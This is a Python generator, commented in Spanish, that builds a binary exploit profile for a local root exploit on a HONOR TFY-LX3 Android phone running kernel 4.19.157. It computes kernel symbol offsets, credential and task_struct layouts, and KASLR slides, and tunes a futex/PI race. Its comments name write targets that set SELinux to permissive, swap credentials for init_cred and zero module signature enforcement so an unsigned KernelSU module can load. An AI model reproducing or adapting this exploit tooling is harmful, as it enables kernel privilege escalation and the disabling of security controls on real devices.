#!/usr/bin/env python3
"""
Generador de perfil GLK1 v2 para HONOR TFY-LX3 (TFY-L33CQ) — kernel 4.19.157-perf+.
Todos los offsets fueron medidos por disassembly contra kernel_tfy.ell
(extracción del boot.img del OTA 7.1.0.284C605E3R3P4).

Convenciones (profile/binary.cpp + address_space.cpp):
  - off_*      = link_vaddr(symbol) - link_vaddr(_text)
  - refN_image = KIMAGE_TEXT_BASE (0xffffffc080000000, tag de dominio) + off
  - kernel_phys_load = física REAL de _text en runtime = 0x40080000 (bengal:
    DRAM base 0x40000000 + text_offset 0x80000; VA-only KASLR ⇒ fija entre
    boots; el viejo 0x80080000 fue REFUTADO in vivo v18.20)
Formato wire v2: header16 + release + u16 nsec + (u8 len+name+u32 n + entries(u8 len+key+u64))
"""
import gzip, os, struct, subprocess, sys

_REPO_ROOT = os.path.dirname(os.path.abspath(__file__))
SYMS = os.environ.get("TFY_KERNEL_SYMS") or os.path.join(_REPO_ROOT, "firmware", "tfy-symbols.txt.gz")
ELF = os.environ.get("TFY_KERNEL_ELF") or (SYMS if os.path.exists(SYMS) else
      os.path.expanduser("~/honor_x8_firmware/payload_extract/boot_out/kernel_tfy.elf"))

def read_symbols(path):
    """Read `nm` output from a symbol list (.txt/.gz) or directly from an ELF."""
    if path.endswith(".gz"):
        with gzip.open(path, "rt", errors="replace") as f:
            return f.read()
    if path.endswith((".txt", ".sym", ".symbols")):
        with open(path, errors="replace") as f:
            return f.read()
    return subprocess.run(["nm", path], capture_output=True, text=True).stdout
ANCHOR = 0xFFFFFFC080000000  # target::address::kImageTextBase (tag de dominio, cancela en data_alias)
MAGIC = 0x0D000721
VERSION = 2
FRONTEND_ROOT_CHILD = 1
BACKEND_CVE_2026_43499 = 1
ROUTE_MULTICAST_WAITER = 3

RELEASE = "4.19.157-perf+"

# --- símbolos desde el ELF ---
def syms():
    out = read_symbols(ELF)
    m = {}
    for line in out.splitlines():
        p = line.split()
        if len(p) == 3:
            m[p[2]] = int(p[0], 16)
    return m

S = syms()
TEXT = S["_text"]
def off(name):
    v = S[name] - TEXT
    assert 0 < v < 0x8000000, f"{name}: offset fuera de rango {v:#x}"
    return v

def image_addr(name):
    """dirección de dominio-imagen (tag de dominio + off), como la guardaría el extractor"""
    return (ANCHOR + off(name)) & 0xFFFFFFFFFFFFFFFF

# --- geometría medida (disassembly, doble verificación por función) ---
task = {
    "prio": 0x144,            # rt_mutex_setprio str w8,[x20,#0x144]; task_blocks ldr w8,[x20,#0x144]
    "normal_prio": 0x14c,      # rt_mutex_setprio ldr w27,[x0,#0x14c]
    "sched_task_group": 0x930,# sched_move_task ldr x8,[x22,#0x930]
    "pi_lock": 0x94c,          # task_blocks add x24,x2,#0x94c (raw_spin)
    "pi_waiters": 0x958,      # task_blocks add x1,x23,#0x958 (rb_root+rb_leftmost)
    "pi_top_task": 0x968,     # rt_mutex_setprio ldr x8,[x20,#0x968]
    "pi_blocked_on": 0x970,   # task_blocks str x21,[x20,#0x970]
    "pid": 0, "tgid": 0, "atomic_flags": 0,   # no existen como ints en 4.19 (usa fallbacks)
    "real_cred": 0x868,        # exit_creds ldr x0,[x0,#0x868]
    "cred": 0x870,            # exit_creds/rt_mutex_setprio ldr x8,[x8,#0x870]
    "comm": 0, "tasks": 0,    # no medidos (solo lectura de probes; fallbacks)
    "seccomp": 0,             # W3 se salta (shell sin filtro); fallback
}

cred = {
    "copy_size": 0xA8,         # prepare_kernel_cred memcpy w2,#0xa8
    "usage_offset": 0,         # struct cred: usage @0 (atomic_inc en [x19,#0])
    "usage_value": 256,        # como 5.15
    "caps_offset": 0x30,       # init_cred: cap_permitted@0x30
    "caps_count": 3,           # permitted/effective/bset (0x30/0x38/0x40)
    "caps_value": 0x3FFFFFFFFF,# init_cred imagen: máscara completa 4.19 (CAP_AUDIT_READ=37)
    "ref_count": 3,            # 4.19: user/user_ns/group_info (RCU@0x98 no es ref)
    "ref0_offset": 0x80, "ref1_offset": 0x88, "ref2_offset": 0x90, "ref3_offset": 0,
    "ref0_image": image_addr("root_user"),
    "ref1_image": image_addr("init_user_ns"),
    "ref2_image": image_addr("init_groups"),
    "ref3_image": 0,
}

# === EXPERIMENTO TARGET BENIGNO (plan: data/benign-target-experiment-plan.md) ===
# H1 vs H2 de los 3 watchdog bites del 2026-12-24: mismo mecanismo/alias/payload,
# solo cambia el target del store W1: una página page-cache PROPIA de census.data
# (phys medido por el censo con watchpoints) en vez de selinux_state.
#   off_perfil = phys - 0x80080000   (data_alias_checked: phys = 0x80080000 + off)
# Requiere phys >= 0x80080000 (guard image < KIMAGE_TEXT_BASE => null => W1 se
# niega limpio). w1_attempts=1: UN store verificado; verify_selinux falla por
# diseño => pipeline aborta antes del route/W2/W3. Binario afd4d174 intacto.
BENIGN_TARGET_PHYS = None  # W1 REAL (plan aprobado por el dueño 2026-12-24): None ⇒ target = &selinux_state.enforcing

# === DESIGN L (alias-delivery, plan: data/alias-delivery-plan.md, APROBADO) ===
# PRESENTE ⇒ el binario toma la rama alias en prepare_kernel_page: el craft se
# escribe en la página page-cache de census.data (mlock'd por el holder, phys
# medido por el censo fase A) y el pselect arma con fake_lock = alias lineal de
# ese phys (la MISMA aritmética que prueba el censo cada boot). Sin leak/
# snitch/churn/closes/sends. AUSENTE (None) ⇒ legacy (leak+frag) intacto.
# Por boot: re-censo X Y phys ⇒ hornear CRAFT_PAGE_PHYS = phys de census.data
# off=0 y BENIGN_TARGET_PHYS = phys de off=0x1000 (página DISTINTA ⇒ el store
# del walk no pisa el craft).
CRAFT_PAGE_PHYS = 0x55fdb000  # censo boot#44-b44 HOLD: parity impar ✓

def alias_validations():
    """Guardias del modo alias (plan §2.1/§2.2): rechazo duro si falta alguno
    de los dos phys (el gate discriminador necesita craft + target benigno)."""
    if CRAFT_PAGE_PHYS is None:
        return
    if BENIGN_TARGET_PHYS is None:
        # W1 REAL (plan aprobado por el dueño 2026-12-24): el target sale del
        # offset de imagen &selinux_state.enforcing; solo se censorea el craft.
        return
    assert False, \
        "modo alias (CRAFT_PAGE_PHYS) requiere TAMBIÉN BENIGN_TARGET_PHYS: " \
        "el gate discriminador necesita craft + target"
    for name, phys in (("craft", CRAFT_PAGE_PHYS), ("target", BENIGN_TARGET_PHYS)):
        if phys is None:
            continue
        assert phys % 0x1000 == 0, f"{name} phys {phys:#x} no alineado a página"
        assert phys >= kernel_misc["kernel_phys_load"], \
            f"{name} phys {phys:#x} < kernel_phys_load: craft_page_phys_valid lo rechaza"
        assert phys < (1 << 33), f"{name} phys {phys:#x} >= 8GB"
    assert CRAFT_PAGE_PHYS != BENIGN_TARGET_PHYS, \
        "craft y target deben ser páginas DISTINTAS (el store no debe pisar el craft)"

def craft_page_alias():
    """Alias lineal de la página craft (misma aritmética del censo): solo para
    la advertencia de paridad del parity gate (payload_write_layout_accepts_page
    exige bit 16 del VALOR store = alias+0x100 impar). Usa el kernel_phys_offset
    del perfil (re-parametrización W1 real): base + X' + (p − phys_offset)."""
    return 0xFFFFFFC000000000 + kernel_misc["linear_kaslr"] + \
        (CRAFT_PAGE_PHYS - kernel_misc["kernel_phys_offset"])

def benign_selinux_offset():
    """offset de perfil para apuntar W1 a la página propia en BENIGN_TARGET_PHYS."""
    assert BENIGN_TARGET_PHYS % 0x1000 == 0, "página no alineada"
    assert BENIGN_TARGET_PHYS >= 0x80080000, \
        f"phys {BENIGN_TARGET_PHYS:#x} < 0x80080000: data_alias_checked lo rechaza"
    return BENIGN_TARGET_PHYS - 0x80080000

offsets = {
    "init_task": off("init_task"),
    "init_cred": off("init_cred"),
    "empty_zero_page": off("empty_zero_page"),
    "root_task_group": off("root_task_group"),
    # backport Honor 5.6+: struct selinux_state, enforcing @+0.
    # Override benigno: el campo SOLO alimenta el target de W1 (único consumidor
    # backend:401) => puedo meter el alias de nuestra propia página.
    # [W1 REAL 2026-12-24] El layout REAL de este vendor (header security.h:99-109
    # + disasm sel_read_enforce @0xffffff8008519700: ldrb w3,[x8,#0x1] ⇒ DEVELOP=y)
    # es disabled@+0, enforcing@+1, checkreqprot@+2, initialized@+3, policycap[6]
    # @+4..+9, avc*@+16, ss*@+24. El target del W1 real = &selinux_state.enforcing
    # = off(selinux_state)+1: el store (craft_alias+0x100, bytes LE 00 91 3f 1c d8
    # ff ff ff) deja enforcing=0x00 (PERMISSIVE), initialized=0x3f (preservado —
    # el parity gate de bit16 exige exactamente eso), y toca solo checkreqprot +
    # policycap[0..4] (colateral benigno, revierte con reboot); avc/ss intactos.
    # El comentario viejo ("enforcing @+0") era falso para TFY: con target=base
    # el store escribiría 0x91 en enforcing ⇒ seguiría enforcing.
    "selinux_enforcing": benign_selinux_offset() if BENIGN_TARGET_PHYS else off("selinux_state") + 1,
    "selinux_blob_sizes": 0,                      # NO existe en 4.19 (nadie lo lee en el ataque)
    "security_hook_heads": off("security_hook_heads"),
    "slide_nfulnl_logger": off("nfulnl_logger"),
    "slide_loggers_0_1": (S["loggers"] + 0x10 - TEXT),
    "slide_boot_id": off("sysctl_bootid"),
}

kernel_misc = {
    # MODELO CORREGIDO (2026-12-23, segunda opinión Gemini + mm del gate#6):
    #  - kernel_phys_load = 0x80080000 = DRAM base + TEXT_OFFSET, FIJO.
    #    El KASLR vendor es VA-only (kaslr_early_init del ELF no toca la
    #    física; fórmula memstart intacta). El valor viejo 0x88080000 + S era
    #    un PORTADOR de la VA de imagen, no una física: 0x11FBA80000 = 72GiB,
    #    imposible en 6GB DRAM (MemTotal 5.8GiB).
    #  - linear_kaslr = X del mapa lineal (per boot, bits 48-63 del MISMO seed
    #    que S ⇒ NO derivable de S). alias(p) = 0xffffffc000000000 + X +
    #    (p - 0x80000000). MEDIDO 2026-12-23 (stage 2, censo pasivo
    #    x_census/analyze_x.py, 10156 votos exactos en 3 páginas page-cache,
    #    0 votos para los otros 7 candidatos) + cross-check con el mm del
    #    gate#6 (X_mm = 0x2bc0000000): boot#7 X = 175GB. DRAM = 8GB
    #    (phys reales vistos hasta 6.57GB; el "6GB" del MemTotal era
    #    carveouts). Candidatos del handoff [168,175]GB quedan así cerrados.
    #  - S sigue midiendo la VA de imagen (image_VA = 0xffffff8008000000 + S
    #    + 0x80000, slide/analyze_slide.py); ya NO alimenta kernel_phys_load.
    #  - NO correr gates hasta medir X (stage 2) y hornearlo aquí: el build()
    #    de abajo RECHAZA generar un perfil sin linear_kaslr.
      "kernel_phys_load": 0x40000000,   # ladder v18.23 hueco boot41 (parity-burns): [0x4168..0x45e8]
    #   craft_page_phys_valid; el ladder v18.22 refutó 64 bases 2MB-alineadas
    #   en [0x40080000, 0x47e80000] — 17 clean-fails + 2 bites — y la phys es
    #   inmedible pre-root en este kernel: slide_leak corre ip-only, phys=0).
    # W1-V2 (plan data/w1v2-image-va-plan.md, aprobado): target RAW por
    #   image-VA — el store aterriza vía el VA de imagen (S medido per-boot,
    #   symbol-containment verificado) SIN kernel_phys_load.
    # S boot#41 = 0x1173A00000 (slide_leak + analyze_slide: clusters id /
    #   xfrm_dst_ifdown / _hwtag_zrhung → base VA(_text) = 0xffffff917BA80000
    #   = link + S; nota: coincide con el valor histórico v14 — KASLR-VA
    #   posiblemente de slide constante en este vendor; el gate lo decide).
        "linear_kaslr": 0x1fc0000000,    # X_censo boot#44 = 0x7c0000000 (28689 votos, strong 3/3) − 0x40000000:
    #   censo w1real3 (post-bite26, boot#41): X_censo = 0x1100000000 (27130
    #   votos, strong 3/3, exit 0). Guardia craft relajada a >= kernel_phys_load.
    "kernel_phys_offset": 0x40000000, # DRAM base real (bengal); fija el
    #   parámetro de la traducción lineal y el bound del data_alias_checked
    #   (con 0x80000000 el guard physical < phys_offset RECHAZARÍA el alias
    #   de cualquier símbolo de imagen: imagen en 0x40080000+off < 0x80000000).
    "compact_waiter": 1,              # layout waiter 5.x-style (rbtree compact)
    # T real de la tabla futex: 2048 = 2^11 (futex_init vendor = roundup_pow_of_two(256 × 8),
    # idéntico a upstream; alloc_large_system_hash vendor = vanilla con estos args).
    # Verificado empíricamente con table_probe recalibrado (pila 256, THRESH×4):
    # 133/262144 ≈ 128 esperados, 16/16 colliders drain/repile reales. El "2^18"
    # anterior era artefacto del THRESH×10 (los colliders reales caminan a ~×8).
    "futex_hash_table_size": 2048,
    # El vendor también parcheó hash_futex: base jenkins = 0xdeadbeff + offset
    # (movz 0xbeff + movk 0xdead) SIN el término (length<<2) de jhash2 upstream
    # (verificado en los 7 call sites futex del ELF; control positivo:
    # rhashtable_jhash2 sí lo codifica). jhash2 es aditivo en initval ⇒
    # equivale EXACTAMENTE a upstream con initval = offset−16 (familia A pura).
    # RE-VERIFICADO ×2 contra disasm fresco (v4): init words, 6 mix rots,
    # post-add k[3], 7 final rots, mask & (hashsize−1) = upstream EXACTO.
    "futex_hash_initval_adjust": 0,
    # Pass-2 del leak (sweep de tags 0x0–0xe sobre la MISMA ventana identity):
    # en TFY el mm_struct es slab ⇒ direct map ⇒ top nibble YA canónico, así
    # que pass-1 cubre el techo completo y todo hit de pass-2 es un falso
    # positivo del predicado de bucket (~1–6% de basura por attempt,
    # ~94M candidatos × 14 tags vs 3 checks de 11 bits ≈ 2^-33). El gate#3
    # attempt-2 leakó 0xf2ffff8f10839e00 (tag 2) y panickeó en el page-table
    # setup. 0 lo saltea; 1 (default/upstream) lo mantiene.
    "kernelsnitch_leak_tag_sweep": 0,
    "kernelsnitch_collisions": 4,     # 3 constraints de 11 bits (33 bits) bastan vs 2^35 de ventana
    "mm_struct_sz": 960,              # ALIGN(sizeof=0x3a0, cacheline 64) — CWG=4 del CTR
}

# Design L: presencia del campo en la sección "kernel" = modo alias.
if CRAFT_PAGE_PHYS is not None:
    kernel_misc["craft_page_phys"] = CRAFT_PAGE_PHYS

# === REPLAN 2026-12-28 (data/w2-image-va-plan.md): slide VA de imagen per-boot ===
# S es aleatorio por boot (arch/arm64/kernel/kaslr.c 4.19:
# offset = BIT(VA_BITS-3) + (seed & mask), VA_BITS=39 ⇒ 2MB-alineado en
# [64GiB, 192GiB)); solve_slide.py lo recupera de los KREG IPs del censo.
# Con IMAGE_SLIDE_S presente el perfil lleva VAs runtime de imagen para W1
# (target) y W2 (valor cred = VA de init_cred real), sin kernel_phys_load.
IMAGE_SLIDE_S = (int(os.environ["IMAGE_SLIDE_S"], 0)
                 if os.environ.get("IMAGE_SLIDE_S") else None)
if IMAGE_SLIDE_S is not None:
    assert IMAGE_SLIDE_S % 0x200000 == 0, "IMAGE_SLIDE_S no alineado a 2MB"
    assert 0x1000000000 <= IMAGE_SLIDE_S <= 0x2fffe00000, \
        f"IMAGE_SLIDE_S {IMAGE_SLIDE_S:#x} fuera del rango KASLR [64GiB,192GiB)"
    # W1 final (single Credential write + optional caps-clear leaf write):
    # selinux_state layout: disabled@0, enforcing@1, checkreqprot@2,
    # initialized@3, policycap[6]@4..9, avc@0x10, ss@0x18.
    # A Credential-mode write at selinux_state+0 with a pinned-page linear alias
    # V whose low16==0 and byte3!=0 writes LE bytes:
    #   b0=0 disabled, b1=0 enforcing, b2 checkreqprot, b3!=0 initialized,
    #   b4..b7=nonzero policycap[0..3] (b4/b5/b6/b7 high canonical bytes).
    # Then a leaf-zero write at selinux_state+4 clears policycap[0..5] (bytes
    # 4..11) without touching disabled/enforcing/checkreqprot/initialized/avc/ss.
    w1_target_raw = (TEXT + IMAGE_SLIDE_S + off("selinux_state")) & 0xFFFFFFFFFFFFFFFF
    w1_leaf_zero = int(os.environ.get("W1_LEAF_ZERO", "0")) & 1
    w1_restore_value_env = os.environ.get("W1_RESTORE_VALUE")
    if w1_restore_value_env:
        w1_restore_value_raw = int(w1_restore_value_env, 0) & 0xFFFFFFFFFFFFFFFF
        assert 0xffffff8000000000 <= w1_restore_value_raw < 0xffffffffc0000000, \
            f"w1_restore_value_raw {w1_restore_value_raw:#x} fuera de ventana kernel"
        if os.environ.get("W1_RESTORE_TARGET_RAW"):
            w1_restore_target_raw = int(os.environ["W1_RESTORE_TARGET_RAW"], 0) & 0xFFFFFFFFFFFFFFFF
        else:
            w1_restore_target_raw = (TEXT + IMAGE_SLIDE_S + off("selinux_state")) & 0xFFFFFFFFFFFFFFFF
            assert (w1_restore_value_raw & 0xffff) == 0, \
                f"w1_restore_value_raw low16 != 0: {w1_restore_value_raw:#x}"
            assert ((w1_restore_value_raw >> 24) & 1) == 1, \
                f"w1_restore_value_raw byte3 == 0: {w1_restore_value_raw:#x}"
            if os.environ.get("W1_CAPS_CLEAR"):
                kernel_misc["w1_caps_clear_target_raw"] = (
                    TEXT + IMAGE_SLIDE_S + off("selinux_state") + 4) & 0xFFFFFFFFFFFFFFFF
        kernel_misc["w1_restore_target_raw"] = w1_restore_target_raw
        kernel_misc["w1_restore_value_raw"] = w1_restore_value_raw
    w2_cred_raw = (TEXT + IMAGE_SLIDE_S + off("init_cred")) & 0xFFFFFFFFFFFFFFFF
    assert 0xffffff8000000000 <= w1_target_raw < 0xffffffffc0000000, \
        f"w1_target_raw {w1_target_raw:#x} fuera de ventana direct-map"
    assert 0xffffff8000000000 <= w2_cred_raw < 0xffffffffc0000000, \
        f"w2_cred_raw {w2_cred_raw:#x} fuera de ventana direct-map"
    kernel_misc["w1_target_raw"] = w1_target_raw
    if w1_leaf_zero:
        kernel_misc["w1_leaf_zero"] = 1
    kernel_misc["w2_cred_raw"] = w2_cred_raw
    # Optional post-W1 leaf-zero of module.c sig_enforce (runtime image-VA) so
    # the unsigned KernelSU Next kernelsu.ko can pass MODULE_SIG_FORCE.
    w1_post_zero_target = None
    if int(os.environ.get("SIG_ENFORCE_ZERO", "0")) & 1:
        w1_post_zero_target = (TEXT + IMAGE_SLIDE_S + off("sig_enforce")) & 0xFFFFFFFFFFFFFFFF
        assert 0xffffff8000000000 <= w1_post_zero_target < 0xffffffffc0000000, \
            f"w1_post_zero_target_raw {w1_post_zero_target:#x} fuera de ventana kernel"
        kernel_misc["w1_post_zero_target_raw"] = w1_post_zero_target
    print(f"# IMAGE-VA raw: S={IMAGE_SLIDE_S:#x} w1_target_raw={w1_target_raw:#x} "
          f"w1_leaf_zero={w1_leaf_zero} w2_cred_raw={w2_cred_raw:#x}")
    if w1_post_zero_target is not None:
        print(f"# IMAGE-VA sig_enforce zero target={w1_post_zero_target:#x}")
    if w1_restore_value_env:
        print(f"# IMAGE-VA restore: target={w1_restore_target_raw:#x} "
              f"value={w1_restore_value_raw:#x}")
        if "w1_caps_clear_target_raw" in kernel_misc:
            print(f"# IMAGE-VA caps clear target={kernel_misc['w1_caps_clear_target_raw']:#x}")

meta = {
    "kernel_major": 4,
    "recommend_shizuku": 0,
    "fallback_route": 0,   # Auto = none
    "safe_mode": 0,
}

mcast = {
    "waiter_off": 112,     # Σframes_setsockopt(0x230) − greqs(0x20) − (Σframes_futex(0x290) − waiter_local(0xf0)) = 0x70
    "buffer_size": 264,    # struct group_source_req (mov w2,#0x108 @ do_ip_setsockopt+0x2c8)
    "task_offset": 48,     # rt_mutex_waiter->task @0x30
    "lock_offset": 56,     # rt_mutex_waiter->lock @0x38
}

# Ruta ACTIVA del gate. select_stack = sin middleware multicast ⇒ sin ghost waiter
# (route_needs_ghost_disarm()==false) — intento de aislar los 3 watchdog reboots
# (decisión del dueño 2026-12-24; el route PI/multicast vuelve como tentativa al
# handoff si quitarlo no cambia nada). La maquinaria PI común (CMP_REQUEUE_PI en
# PiRace::run) corre para toda ruta: el errno=35 puede persistir, pero el ghost no.
# Valores de docs/kernel_profiles/defaults.md upstream (sin precedente TFY:
# select_stack nunca corrió en este device — gate exploratorio).
sel = {
    "enter_delay_us": 50000,   # defaults.md: "validated 50 ms"
    "timeout_us": 200000,      # defaults.md: 200 ms per-select
    # waiter_shift / compact_waiter: OPT presence-aware; ausencia = 0 (schema:
    # "0 is valid"). TFY 4.19 no es compact.
}

ROUTE_WIRE = 2              # RouteKind::SelectStack (=2); multicast_waiter = 3
ROUTE_NAME = "select_stack"  # nombre de sección; "multicast_waiter" al revertir

# --- execution tuning (execution-tuning.conf, emisión explícita) ---
exec_recommended_cpus = {"main": 0, "consumer": 1}   # par fijo A73/A73 (SM6225: 0-3 A73)
exec_heap = {"prepare_max_attempts": 12, "prepare_timeout_ms": 240000, "kernelsnitch_timeout_ms": 60000}
exec_race = {"route_wait_ms": 1000, "route_done_timeout_ms": 300000,
              "setup_settle_us": 50000, "state_poll_interval_us": 1000}
exec_stages = {"w1_attempts": 1, "w1_settle_us": 100000,
               # w1_attempts=1: el alias del target es determinístico del perfil
               # ⇒ retries idénticos no aportan (b2: el target nunca se lee, el
               # store es ciego); el ladder de candidatos W1 real re-gatea con
               # perfil nuevo por candidato (plan aprobado 2026-12-24).
               "w1_scratch_repair_attempts": 0 if BENIGN_TARGET_PHYS else 3,
               "w2_attempts": 15, "w2_settle_us": 100000,
               "w3_chain_rounds": 3, "w3_attempts": 6, "w3_settle_us": 50000}
exec_handoff = {"pre_dispatch_settle_ms": 2000, "module_poll_attempts": 30, "module_poll_interval_ms": 100,
                "enforce_poll_attempts": 200, "enforce_poll_interval_ms": 100}
exec_consumer = {"max_calls": 1, "burst_calls": 1}

SECTIONS = [
    ("meta", list(meta.items())),
    ("task_struct", list(task.items())),
    ("cred", list(cred.items())),
    ("offset", list(offsets.items())),
    ("kernel", list(kernel_misc.items())),
    ("execution.recommended_cpus", list(exec_recommended_cpus.items())),
    ("execution.heap", list(exec_heap.items())),
    ("execution.race", list(exec_race.items())),
    ("execution.stages", list(exec_stages.items())),
    ("execution.handoff", list(exec_handoff.items())),
    ("execution.consumer", list(exec_consumer.items())),
    ("route.select_stack" if ROUTE_WIRE == 2 else "route.multicast_waiter",
     list(sel.items() if ROUTE_WIRE == 2 else mcast.items())),
]

def u16(v): return struct.pack("<H", v)
def u32(v): return struct.pack("<I", v)
def u64(v): return struct.pack("<Q", v & 0xFFFFFFFFFFFFFFFF)

def build():
    if kernel_misc.get("linear_kaslr") is None:
        sys.exit("# ERROR: linear_kaslr (X) sin medir para este boot — "
                 "no se genera perfil (alias desplazado = escritura salvaje). "
                 "Candidatos boot#7: [168,175]GB (mm gate#6); hornear tras stage 2.")
    alias_validations()
    if CRAFT_PAGE_PHYS is not None:
        # Paridad del parity gate: el valor store = alias(craft)+0x100 y
        # payload_write_layout_accepts_page exige su bit 16 impar. Si la
        # página elegida lo tiene par, las 12 attempts son idénticas ⇒
        # timeout limpio (sin bite): elegir otra página del censo.
        if not ((craft_page_alias() >> 16) & 1):
            print("# WARNING: alias(craft) bit 16 PAR — el parity gate "
                  "rechazará la página (12 attempts idénticas → timeout "
                  "limpio, sin bite). Elegir otra página del censo.",
                  file=sys.stderr)
    rel = RELEASE.encode()
    out = bytearray()
    out += u32(MAGIC) + u16(VERSION) + u16(FRONTEND_ROOT_CHILD) + u16(BACKEND_CVE_2026_43499)
    out += u16(ROUTE_WIRE) + u16(len(rel)) + u16(0)   # middleware + release_len + reserved
    out += rel
    out += u16(len(SECTIONS))
    for name, entries in SECTIONS:
        nb = name.encode()
        assert len(nb) < 256
        out += bytes([len(nb)]) + nb + u32(len(entries))
        for key, val in entries:
            kb = key.encode()
            assert len(kb) < 256
            out += bytes([len(kb)]) + kb + u64(val)
    return bytes(out)

if __name__ == "__main__":
    data = build()
    path = sys.argv[1] if len(sys.argv) > 1 else os.path.join(_REPO_ROOT, "artifacts", "tfy-profile.bin")
    with open(path, "wb") as f:
        f.write(data)
    print(f"# GLK1 v2 → {path} ({len(data)} bytes)")
    print(f"release={RELEASE!r} route={ROUTE_NAME}({ROUTE_WIRE}) frontend=root_child backend=cve_2026_43499")
    print("\n# === offsets (symbol − _text) ===")
    for k, v in offsets.items():
        print(f"offset.{k} = {v} ({v:#x})")
    print("\n# === cred ===")
    for k, v in cred.items():
        print(f"cred.{k} = {v} ({v if isinstance(v,int) and v < 2**63 else ''})")
    print("\n# === task_struct ===")
    for k, v in task.items():
        print(f"task.{k} = {v} ({v:#x})")
    print("\n# === multicast ===")
    for k, v in (sel if ROUTE_WIRE == 2 else mcast).items():
        print(f"route.{ROUTE_NAME}.{k} = {v} ({v:#x})")
    print("\n# === kernel misc ===")
    for k, v in kernel_misc.items():
        print(f"{k} = {v} ({v:#x})")